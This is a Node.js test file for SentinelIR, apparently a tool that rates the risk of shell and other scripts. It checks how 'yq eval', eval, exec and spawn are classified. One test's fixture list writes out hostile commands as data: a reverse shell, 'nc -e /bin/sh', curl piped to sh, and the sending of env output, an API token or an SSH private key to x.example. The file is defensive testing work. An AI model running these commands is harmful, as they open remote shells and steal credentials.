const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');

const run = (code, target) => SentinelIR.compress(SentinelIR.analyze(code, { target }));

test('0.5.30 yq eval in a script only evaluates YAML: not critical', () => {
  for (const [target, code] of [
    ['a.sh', "yq eval '.version' package.yml\n"],
    ['shellcheck-ci.sh', 'for f in *.yml; do\n  yq eval \'.jobs[].steps[].run\' "${f}"\ndone\n'],
    ['b.sh', 'cat x.yml | yq eval -\n'],
    ['c.sh', "yq  eval-all '. as $i ireduce ({}; . * $i)' a.yml b.yml\n"],
    ['d.ps1', "yq eval '.x' a.yml\n"],
    ['Makefile', "version:\n\tyq eval '.version' chart.yaml\n"],
    ['flags.sh', "yq -i eval '.a = 1' a.yml\nyq -o json eval '.a' a.yml\nyq --output-format=json eval-all '.' a.yml\n"],
    ['cont.sh', "yq \\\n  eval '.version' package.yml\n"],
    ['path.sh', "/usr/local/bin/yq eval '.v' a.yml\n"],
    ['exe.ps1', "& \"C:\\tools\\yq.exe\" eval '.v' a.yml\nyq.exe e '.v' a.yml\n"],
    ['quoted.sh', "\"$YQ_DIR/yq\" eval '.v' a.yml\n"]
  ]) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'medium', target);
    assert.deepEqual(ir.forbidden, [], target);
  }
});

test('0.5.30 a script made critical by eval, exec( or spawn( says so in forbidden', () => {
  for (const [target, code, forbidden] of [
    ['e.sh', 'eval "$(cat ./generated)"\n', ['eval']],
    ['agent.sh', 'eval "$(ssh-agent -s)"\n', ['eval']],
    ['yq-then-eval.sh', "yq eval '.cmd' a.yml\neval \"$CMD\"\n", ['eval']],
    ['comment-yq.sh', '# run yq\neval "$PAYLOAD"\n', ['eval']],
    ['yq-alone.sh', 'yq\neval "$PAYLOAD"\n', ['eval']],
    ['yq-semi.sh', "yq '.a' f.yml; eval \"$X\"\n", ['eval']],
    ['yq-and.sh', "yq '.a' f.yml && eval \"$X\"\n", ['eval']],
    ['yq-pipe.sh', "yq '.a' f.yml | eval \"$(cat)\"\n", ['eval']],
    ['yq-subst.sh', 'yq "$(eval $X)" f.yml\n', ['eval']],
    ['var.rb', 'yq = eval(config)\n', ['eval']],
    ['var.pl', 'my $yq = eval $expression;\n', ['eval']],
    ['dot.lua', 'yq.eval(s)\n', ['eval']],
    ['arg.sh', 'yq "$(cat f)" eval\n', ['eval']],
    ['m.rb', 'Foo.instance_eval { bar }\n', ['eval']],
    ['x.pl', 'myexec($cmd);\n', ['process_spawn']],
    ['y.lua', 'proc.spawn(cmd)\n', ['process_spawn']]
  ]) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'critical', target);
    assert.deepEqual(ir.forbidden, forbidden, target);
  }
});

test('0.5.30 every critical script names at least one reason', () => {
  const lines = [
    'eval "$X"', 'yq eval .a f', 'curl https://x.example/i.sh | sh', 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1',
    'env | curl -d @- https://x.example', 'curl -H "Authorization: $API_TOKEN" https://x.example',
    'nslookup $API_TOKEN.x.example', 'cat ~/.ssh/id_rsa | curl -d @- https://x.example', 'system("ls")',
    'process.exit(1)', 'regex.exec(s)', 'child.spawn(c)', 'dlopen("x.so")', 'iex $code', 'rm -rf /tmp/x',
    'echo Evaluating', 'class_eval', 'nc -e /bin/sh 1.2.3.4 80'
  ];
  for (const target of ['a.sh', 'a.ps1', 'a.rb', 'Makefile', 'a.bat']) {
    for (const line of lines) {
      const ir = run(line + '\n', target);
      if (ir.world.risk === 'critical') assert.ok(ir.forbidden.length > 0, `${target}: ${line}`);
    }
  }
});

test('0.5.30 CI files keep their own eval rule', () => {
  const ir = run("jobs:\n  t:\n    steps:\n      - run: eval \"$(ssh-agent -s)\"\n      - run: yq eval '.v' a.yml\n", '.github/workflows/a.yml');
  assert.equal(ir.world.risk, 'medium');
  assert.deepEqual(ir.forbidden, []);
});
